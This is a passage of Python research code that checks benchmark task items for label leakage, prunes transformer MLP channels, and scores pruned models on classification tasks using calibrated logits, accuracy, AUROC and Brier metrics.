            low = it.raw_input.lower()
            words = set(re.findall(r"[a-z]+", low))
            hit = sorted(words & BANNED_LEAKAGE_WORDS)
            for sub in BANNED_LEAKAGE_SUBSTRINGS:
                if sub in low:
                    hit.append(sub)
            if hit:
                leaks.append((it.item_id, ",".join(hit)))
        assert not leaks, f"{name}: leakage words found in raw_input: {leaks}"

        report[name] = {
            "n_donor": len(task.donor),
            "n_eval": len(task.eval),
            "donor_class_counts": {task.labels[i]: donor_counts[i] for i in range(k)},
            "eval_class_counts": {task.labels[i]: eval_counts[i] for i in range(k)},
            "ngram4_overlap": len(ng_overlap),
            "key_term_overlap": kt_overlap,
            "leakage_hits": leaks,
            "clean": True,
        }

    report["all_clean"] = True
    return report


# ---------------------------------------------------------------------------
# Token resolution, pruning & 0-decode-token calibrated evaluation
# ---------------------------------------------------------------------------

def resolve_label_token_ids(tokenizer: Any, labels: Sequence[str]) -> List[int]:
    """Resolve each label to a strictly distinct single token ID."""
    ids: List[int] = []
    for lbl in labels:
        cand = tokenizer.encode(" " + lbl, add_special_tokens=False)
        if len(cand) == 1:
            ids.append(int(cand[0]))
            continue
        cand_no_sp = tokenizer.encode(lbl, add_special_tokens=False)
        assert len(cand_no_sp) == 1, (
            f"Label {lbl!r} does not tokenize to a single token: "
            f"' {lbl}' -> {cand}, '{lbl}' -> {cand_no_sp}"
        )
        ids.append(int(cand_no_sp[0]))
    assert len(set(ids)) == len(ids), f"Duplicate token IDs for labels {list(labels)}: {ids}"
    return ids


def apply_micro_jev_pruning(
    model: Any,
    profile: Optional[Dict[int, np.ndarray]],
    keep_ratio: float,
    layers: Sequence[int],
) -> Dict[int, np.ndarray]:
    """Apply MLP down_proj channel carving on `layers` (Attention/Embeddings/Norms untouched).

    - `keep_ratio <= 0.0` (`bare_0pct`): zeros down_proj on all `layers`.
    - `keep_ratio >= 1.0`: no-op.
    - `0.0 < keep_ratio < 1.0`: delegates to `rcore.operators.carve_core`.
    """
    all_layers = get_transformer_layers(model)
    idxs = list(layers)
    if keep_ratio <= 0.0:
        masks: Dict[int, np.ndarray] = {}
        with torch.no_grad():
            for li in idxs:
                w = all_layers[li].mlp.down_proj.weight
                w.zero_()
                masks[li] = np.zeros(w.shape[1], dtype=bool)
        return masks
    if keep_ratio >= 1.0:
        masks = {}
        for li in idxs:
            d_ff = all_layers[li].mlp.down_proj.weight.shape[1]
            masks[li] = np.ones(d_ff, dtype=bool)
        return masks
    assert profile is not None, "profile is required when 0 < keep_ratio < 1"
    return carve_core(model, profile, keep_ratio=float(keep_ratio), layers=idxs)


def score_micro_jev_channels(
    model: Any,
    tokenizer: Any,
    donor_prompts: Sequence[str],
    *,
    law: str = "pullback",
    layers: Optional[Sequence[int]] = None,
    pullback_grams: Optional[Dict[int, torch.Tensor]] = None,
    max_seq_tokens_for_all: int = 96,
) -> Dict[int, np.ndarray]:
    """Wrapper scoring MLP channels on donor prompts for Micro-Jev carving."""
    return score_channels(
        model,
        tokenizer,
        donor_prompts,
        law=law,
        layers=layers,
        token_slice="all",
        pullback_grams=pullback_grams,
        max_seq_tokens_for_all=max_seq_tokens_for_all,
    )


def _sigmoid_f64(z: np.ndarray) -> np.ndarray:
    z_clip = np.clip(z, -60.0, 60.0)
    return 1.0 / (1.0 + np.exp(-z_clip))


def _softmax_f64(logits: np.ndarray) -> np.ndarray:
    shifted = logits - np.max(logits, axis=-1, keepdims=True)
    shifted = np.clip(shifted, -60.0, 60.0)
    ex = np.exp(shifted)
    return ex / np.sum(ex, axis=-1, keepdims=True)


@torch.no_grad()
def _collect_label_logits(
    model: Any,
    tokenizer: Any,
    prompts: Sequence[str],
    label_ids: Sequence[int],
    *,
    batch_size: int = 16,
    measure_latency: bool = False,
) -> Tuple[np.ndarray, Optional[float]]:
    pad_id = tokenizer.pad_token_id if tokenizer.pad_token_id is not None else 0
    dev = get_model_device(model)
    seqs = [tokenizer.encode(p, add_special_tokens=True) for p in prompts]
    n = len(seqs)
    k = len(label_ids)
    out = np.zeros((n, k), dtype=np.float64)
    lid_t = torch.tensor(list(label_ids), dtype=torch.long, device=dev)

    for st in range(0, n, batch_size):
        batch = seqs[st : st + batch_size]
        max_len = max(len(s) for s in batch)
        input_ids = torch.full((len(batch), max_len), pad_id, dtype=torch.long)
        attn_mask = torch.zeros((len(batch), max_len), dtype=torch.long)
        for bi, s in enumerate(batch):
            input_ids[bi, : len(s)] = torch.tensor(s, dtype=torch.long)
            attn_mask[bi, : len(s)] = 1
        logits = model(input_ids=input_ids.to(dev), attention_mask=attn_mask.to(dev)).logits
        lid_on_logits = lid_t.to(logits.device)
        for bi, s in enumerate(batch):
            last_pos = len(s) - 1
            out[st + bi, :] = logits[bi, last_pos, lid_on_logits].detach().double().cpu().numpy()

    p50_ms: Optional[float] = None
    if measure_latency and n > 0:
        n_time = min(12, n)
        # Warm up 1 pass
        w_ids = torch.tensor([seqs[0]], dtype=torch.long, device=dev)
        _ = model(input_ids=w_ids)
        if dev.type == "cuda":
            torch.cuda.synchronize()
        times_ms: List[float] = []
        for i in range(n_time):
            t_ids = torch.tensor([seqs[i]], dtype=torch.long, device=dev)
            if dev.type == "cuda":
                torch.cuda.synchronize()
            t0 = time.perf_counter()
            _ = model(input_ids=t_ids)
            if dev.type == "cuda":
                torch.cuda.synchronize()
            times_ms.append((time.perf_counter() - t0) * 1000.0)
        p50_ms = float(np.median(times_ms))

    return out, p50_ms


def evaluate_micro_jev_task(
    model: Any,
    tokenizer: Any,
    task: MicroJevTask,
    *,
    batch_size: int = 16,
    measure_latency: bool = False,
) -> Dict[str, Any]:
    """0-decode-token Micro-Jev evaluation with donor-only mean logit bias calibration."""
    label_ids = resolve_label_token_ids(tokenizer, task.labels)
    donor_prompts = [it.prompt for it in task.donor]
    eval_prompts = [it.prompt for it in task.eval]
    y_donor = np.array([it.label_idx for it in task.donor], dtype=np.int64)
    y_eval = np.array([it.label_idx for it in task.eval], dtype=np.int64)

    logits_donor, _ = _collect_label_logits(
        model, tokenizer, donor_prompts, label_ids, batch_size=batch_size, measure_latency=False
    )
    logits_eval, p50_ms = _collect_label_logits(
        model, tokenizer, eval_prompts, label_ids, batch_size=batch_size, measure_latency=measure_latency
    )

    # Guard against NaN/Inf from extreme pruning
    logits_donor = np.nan_to_num(logits_donor, nan=0.0, posinf=60.0, neginf=-60.0)
    logits_eval = np.nan_to_num(logits_eval, nan=0.0, posinf=60.0, neginf=-60.0)

    if task.is_binary:
        assert len(task.labels) == 2
        y_d_bin = (y_donor == 0).astype(np.float64)
        y_e_bin = (y_eval == 0).astype(np.float64)
        z_donor = logits_donor[:, 0] - logits_donor[:, 1]
        z_eval = logits_eval[:, 0] - logits_eval[:, 1]

        # Class-balanced donor mean logit bias (ZERO eval leakage)
        mean_pos = float(np.mean(z_donor[y_d_bin == 1.0]))
        mean_neg = float(np.mean(z_donor[y_d_bin == 0.0]))
        b_donor = 0.5 * (mean_pos + mean_neg)
        z_cal = z_eval - b_donor

        p_raw = _sigmoid_f64(z_eval)
        p_cal = _sigmoid_f64(z_cal)

        pred_raw = (z_eval > 0.0).astype(np.float64)
        pred_cal = (z_cal > 0.0).astype(np.float64)

        raw_acc = float(np.mean(pred_raw == y_e_bin))
        cal_acc = float(np.mean(pred_cal == y_e_bin))
        try:
            auroc = float(roc_auc_score(y_e_bin, z_eval))
        except ValueError:
            auroc = 0.5
        raw_brier = float(np.mean((p_raw - y_e_bin) ** 2))
        cal_brier = float(np.mean((p_cal - y_e_bin) ** 2))
        donor_bias_out: Any = round(float(b_donor), 4)
    else:
        k = len(task.labels)
        # Class-balanced donor mean logit vector (ZERO eval leakage)
        class_means = [np.mean(logits_donor[y_donor == c], axis=0) for c in range(k)]
        b_vec = np.mean(np.stack(class_means, axis=0), axis=0)
        z_cal = logits_eval - b_vec[None, :]

        p_raw = _softmax_f64(logits_eval)
        p_cal = _softmax_f64(z_cal)

        pred_raw = np.argmax(logits_eval, axis=-1)
        pred_cal = np.argmax(z_cal, axis=-1)

        raw_acc = float(np.mean(pred_raw == y_eval))
        cal_acc = float(np.mean(pred_cal == y_eval))
        try:
            auroc = float(roc_auc_score(y_eval, p_cal, multi_class="ovr", average="macro"))
        except ValueError:
            auroc = 0.5
        y_oh = np.eye(k, dtype=np.float64)[y_eval]
        raw_brier = float(np.mean(np.sum((p_raw - y_oh) ** 2, axis=-1)))
        cal_brier = float(np.mean(np.sum((p_cal - y_oh) ** 2, axis=-1)))
        donor_bias_out = [round(float(x), 4) for x in b_vec.tolist()]

    res: Dict[str, Any] = {
        "task": task.name,
        "raw_acc": round(raw_acc, 4),
        "cal_acc": round(cal_acc, 4),
        "auroc": round(auroc, 4),
        "raw_brier": round(raw_brier, 4),
        "cal_brier": round(cal_brier, 4),
        "donor_bias": donor_bias_out,
        "n_donor": len(task.donor),
        "n_eval": len(task.eval),
    }
    if p50_ms is not None:
        res["p50_ms"] = round(p50_ms, 2)
    return res
